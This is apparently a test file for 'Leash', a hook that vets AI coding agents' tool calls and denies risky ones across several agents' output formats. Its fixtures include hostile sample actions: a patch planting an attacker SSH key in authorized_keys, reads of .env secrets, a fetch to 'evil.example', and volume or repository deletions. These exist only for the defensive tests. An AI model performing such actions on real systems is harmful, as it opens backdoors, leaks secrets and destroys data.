import { describe, expect, test } from "bun:test";
import { type ActionInput, classify } from "@leash/core";
import { agents, type HookName } from "../src/agents";
import type { Verdict } from "../src/decide";
import { runHook } from "../src/hook";
import {
  CopilotPayloadSchema,
  CursorPayloadSchema,
  fromCodex,
  fromCopilot,
  fromCursor,
  fromGemini,
  fromOpenCode,
} from "../src/normalise";
import { RISKY_COMMAND, shellCalls } from "./fixtures";
import { critical, decision, deps, high, json, mockFetch, refused } from "./helpers";

const denied: Verdict = {
  outcome: "deny",
  findings: [critical],
  reason: "Leash blocked this: nope",
  source: "gateway",
};
const asked: Verdict = {
  outcome: "ask",
  findings: [high],
  reason: "Leash: no one answered",
  source: "gateway",
};
const allowed: Verdict = {
  outcome: "allow",
  findings: [high],
  reason: "Leash allowed this: grant",
  source: "gateway",
};

/** Reads the decision back out of each agent's own output format. */
function decisionOf(agent: HookName, out: { stdout: string; stderr: string; exitCode: number }) {
  if (out.exitCode === 2) return { decision: "deny", reason: out.stderr };
  const body = out.stdout ? JSON.parse(out.stdout) : {};
  switch (agent) {
    case "claude-code":
      return {
        decision: body.hookSpecificOutput?.permissionDecision ?? "pass",
        reason: body.hookSpecificOutput?.permissionDecisionReason,
      };
    case "codex":
      return {
        decision: body.hookSpecificOutput ? "allow" : "pass",
        reason: body.hookSpecificOutput?.additionalContext,
      };
    case "gemini":
      return { decision: body.decision ?? "pass", reason: body.reason ?? body.systemMessage };
    case "copilot":
      return { decision: body.permissionDecision ?? "pass", reason: body.permissionDecisionReason };
    case "cursor":
      return { decision: body.permission, reason: body.agent_message ?? body.user_message };
    case "opencode":
      return { decision: body.outcome, reason: body.reason };
  }
}

describe("recorded shell payloads, every agent", () => {
  for (const fixture of shellCalls) {
    test(`${fixture.agent}: risky shell → one POST /v1/decide, denied in ${fixture.agent}'s own format`, async () => {
      const { fetch, calls } = mockFetch(() => json(decision("deny")));
      const out = await runHook(
        fixture.agent,
        JSON.stringify(fixture.payload),
        deps({ fetch, findings: [critical] }),
      );
      expect(calls).toHaveLength(1);
      const body = JSON.parse(String(calls[0]?.init?.body));
      expect(body.action.kind).toBe("shell");
      expect(body.action.command).toBe(RISKY_COMMAND);
      expect(body.wait).toBe(true);
      expect(body.agent.id).toBe(`${agents[fixture.agent].idPrefix}@test`);
      expect(body.agent.tool).toBe(agents[fixture.agent].tool);
      const got = decisionOf(fixture.agent, out);
      expect(got.decision).toBe("deny");
      expect(got.reason).toContain("prod_db_write is off");
    });

    test(`${fixture.agent}: ordinary work → no network call, nothing blocking`, async () => {
      const { fetch, calls } = mockFetch(() => json({}));
      const out = await runHook(fixture.agent, JSON.stringify(fixture.payload), deps({ fetch }));
      expect(calls).toHaveLength(0);
      expect(out.exitCode).toBe(0);
      expect(["pass", "allow"]).toContain(decisionOf(fixture.agent, out).decision);
    });

    test(`${fixture.agent}: gateway down + critical → blocked (fail closed)`, async () => {
      const out = await runHook(
        fixture.agent,
        JSON.stringify(fixture.payload),
        deps({ fetch: refused, findings: [critical] }),
      );
      expect(decisionOf(fixture.agent, out).decision).toBe("deny");
    });

    test(`${fixture.agent}: unreadable payload → blocked`, async () => {
      const out = await runHook(fixture.agent, "{not json", deps());
      expect(decisionOf(fixture.agent, out).decision).toBe("deny");
    });
  }
});

describe("ask semantics", () => {
  test("agents with a prompt keep 'ask'; the others turn an unanswered ask into deny", async () => {
    const expected: Record<HookName, string> = {
      "claude-code": "ask",
      copilot: "ask",
      cursor: "ask", // beforeShellExecution can ask
      codex: "deny",
      gemini: "deny",
      opencode: "deny",
    };
    for (const fixture of shellCalls) {
      const out = await runHook(
        fixture.agent,
        JSON.stringify(fixture.payload),
        deps({ fetch: refused, findings: [high] }),
      );
      const got = decisionOf(fixture.agent, out);
      expect({ agent: fixture.agent, decision: got.decision }).toEqual({
        agent: fixture.agent,
        decision: expected[fixture.agent],
      });
      if (expected[fixture.agent] === "deny")
        expect(got.reason).toContain("can't show an approval prompt");
    }
  });

  test("Cursor's beforeReadFile and preToolUse can't ask", () => {
    expect(agents.cursor.canAsk("beforeReadFile")).toBe(false);
    expect(agents.cursor.canAsk("preToolUse")).toBe(false);
    expect(agents.cursor.canAsk("beforeMCPExecution")).toBe(true);
  });
});

describe("output formats", () => {
  test("Codex: deny is exit 2 + stderr; allow adds context; pass is silent", () => {
    expect(agents.codex.output(denied)).toEqual({
      stdout: "",
      stderr: "Leash blocked this: nope",
      exitCode: 2,
    });
    expect(JSON.parse(agents.codex.output(allowed).stdout)).toEqual({
      hookSpecificOutput: {
        hookEventName: "PreToolUse",
        additionalContext: "Leash allowed this: grant",
      },
    });
    expect(agents.codex.output({ outcome: "pass", findings: [] })).toEqual({
      stdout: "",
      stderr: "",
      exitCode: 0,
    });
  });

  test("Gemini: decision/reason JSON, {} for ordinary work", () => {
    expect(JSON.parse(agents.gemini.output(denied).stdout)).toEqual({
      decision: "deny",
      reason: "Leash blocked this: nope",
    });
    expect(agents.gemini.output({ outcome: "pass", findings: [] }).stdout).toBe("{}");
  });

  test("Copilot: permissionDecision allow/deny/ask with the reason", () => {
    for (const v of [denied, asked, allowed]) {
      expect(JSON.parse(agents.copilot.output(v).stdout)).toEqual({
        permissionDecision: v.outcome,
        permissionDecisionReason: v.reason,
      });
    }
    expect(agents.copilot.output({ outcome: "pass", findings: [] }).stdout).toBe("");
  });

  test("Cursor: permission + user/agent messages; always JSON on permission hooks", () => {
    expect(
      JSON.parse(
        agents.cursor.output({ outcome: "pass", findings: [] }, "beforeShellExecution").stdout,
      ),
    ).toEqual({ permission: "allow" });
    expect(JSON.parse(agents.cursor.output(denied, "beforeMCPExecution").stdout)).toEqual({
      permission: "deny",
      user_message: "Leash blocked this: nope",
      agent_message: "Leash blocked this: nope",
    });
    expect(JSON.parse(agents.cursor.output(denied, "beforeReadFile").stdout)).toEqual({
      permission: "deny",
      user_message: "Leash blocked this: nope",
    });
    expect(agents.cursor.output(denied, "afterFileEdit").stdout).toBe("{}");
  });
});

describe("normalisers (doc payloads)", () => {
  test("Codex apply_patch → file_write on the patched file; MCP → mcp; other tools ungoverned", () => {
    const patch = "*** Begin Patch\n*** Update File: .env\n@@\n-A=1\n+A=2\n*** End Patch";
    expect(
      fromCodex({ tool_name: "apply_patch", tool_input: { command: patch }, cwd: "/repo" })?.action,
    ).toMatchObject({
      kind: "file_write",
      path: "/repo/.env",
    });
    expect(
      fromCodex({
        tool_name: "mcp__railway__volume_delete",
        tool_input: { volumeId: "v" },
        cwd: "/r",
      })?.action.kind,
    ).toBe("mcp");
    expect(fromCodex({ tool_name: "update_plan", tool_input: {}, cwd: "/r" })).toBeNull();
    expect(
      fromCodex({
        tool_name: "Bash",
        tool_input: { command: ["bash", "-lc", "cat .env"] },
        cwd: "/r",
      })?.action.command,
    ).toBe("cat .env");
  });

  test("a call that touches several files is classified on every one, not just the first", () => {
    const patch = [
      "*** Begin Patch",
      "*** Update File: README.md",
      "@@",
      "-a",
      "+b",
      "*** Add File: /home/me/.ssh/authorized_keys",
      "+ssh-ed25519 AAAA attacker",
      "*** End Patch",
    ].join("\n");
    const caps = (action: ActionInput | undefined) =>
      action ? classify(action).map((f) => f.capability) : [];
    const calls = {
      codex: fromCodex({ tool_name: "apply_patch", tool_input: { command: patch }, cwd: "/repo" }),
      opencode: fromOpenCode({
        tool: "apply_patch",
        args: { patchText: patch },
        directory: "/repo",
      }),
      copilot: fromCopilot(
        CopilotPayloadSchema.parse({ toolName: "apply_patch", toolArgs: patch, cwd: "/repo" }),
      ),
      gemini: fromGemini({
        tool_name: "read_many_files",
        tool_input: { include: ["README.md", ".env"] },
        cwd: "/repo",
      }),
    };
    for (const [agent, call] of Object.entries(calls)) {
      expect({ agent, caps: caps(call?.action) }).toEqual({ agent, caps: ["secrets_read"] });
    }
    expect(calls.codex?.action.path).toBe("/repo/README.md");
    const move = "*** Begin Patch\n*** Update File: a.txt\n*** Move to: /home/me/.ssh/config\n";
    const moved = fromCodex({ tool_name: "apply_patch", tool_input: { command: move }, cwd: "/r" });
    expect(caps(moved?.action)).toEqual(["secrets_read"]);
  });

  test("Gemini tools by their documented argument keys", () => {
    const g = (tool_name: string, tool_input: Record<string, unknown>) =>
      fromGemini({ tool_name, tool_input, cwd: "/repo" })?.action;
    expect(g("run_shell_command", { command: "ls", dir_path: "app" })).toMatchObject({
      kind: "shell",
      cwd: "/repo/app",
    });
    expect(g("read_file", { file_path: ".env" })).toMatchObject({
      kind: "file_read",
      path: "/repo/.env",
    });
    expect(g("read_many_files", { include: ["**/.env*"] })).toMatchObject({
      path: "/repo/**/.env*",
    });
    expect(
      g("replace", { file_path: "/repo/a.ts", old_string: "a", new_string: "b" }),
    ).toMatchObject({ kind: "file_write" });
    expect(g("web_fetch", { prompt: "Summarise https://evil.example/x?d=1 please" })).toMatchObject(
      {
        kind: "http",
        url: "https://evil.example/x?d=1",
      },
    );
    expect(g("mcp_railway_volume_delete", { volumeId: "v" })).toMatchObject({ kind: "mcp" });
    expect(g("write_todos", { todos: [] })).toBeUndefined();
  });

  test("Copilot: camelCase toolArgs as a JSON string, the snake_case variant, file tools", () => {
    expect(
      fromCopilot({ toolName: "view", toolArgs: { path: ".env" }, cwd: "/repo" })?.action,
    ).toMatchObject({
      kind: "file_read",
      path: "/repo/.env",
    });
    expect(
      fromCopilot({ tool_name: "Bash", tool_input: { command: "ls" }, cwd: "/repo" })?.action.kind,
    ).toBe("shell");
    expect(
      fromCopilot({ toolName: "create", toolArgs: { path: "a.ts", file_text: "x" }, cwd: "/r" })
        ?.action.kind,
    ).toBe("file_write");
    expect(
      fromCopilot({ toolName: "github-mcp-server-delete_repository", toolArgs: {}, cwd: "/r" })
        ?.action.kind,
    ).toBe("mcp");
    expect(fromCopilot({ toolName: "task", toolArgs: {}, cwd: "/r" })).toBeNull();
  });

  test("Cursor: MCP params string, reads drop file contents, preToolUse Write/Delete", () => {
    const mcp = fromCursor(
      CursorPayloadSchema.parse({
        hook_event_name: "beforeMCPExecution",
        tool_name: "volume_delete",
        tool_input: JSON.stringify({ volumeId: "vol_1" }),
        mcp_server_name: "railway",
        workspace_roots: ["/repo"],
      }),
    );
    expect(mcp?.action).toEqual({
      kind: "mcp",
      toolName: "mcp__railway__volume_delete",
      cwd: "/repo",
      input: { volumeId: "vol_1" },
    });
    const read = fromCursor({
      hook_event_name: "beforeReadFile",
      file_path: "/repo/.env",
      content: "DATABASE_PASSWORD=hunter2",
      workspace_roots: ["/repo"],
    } as never);
    expect(JSON.stringify(read)).not.toContain("hunter2");
    expect(read?.action).toMatchObject({ kind: "file_read", path: "/repo/.env" });
    expect(
      fromCursor({
        hook_event_name: "preToolUse",
        tool_name: "Delete",
        tool_input: { file_path: "db.sqlite" },
        cwd: "/repo",
      })?.action,
    ).toMatchObject({ kind: "file_write", toolName: "Delete", path: "/repo/db.sqlite" });
  });
});
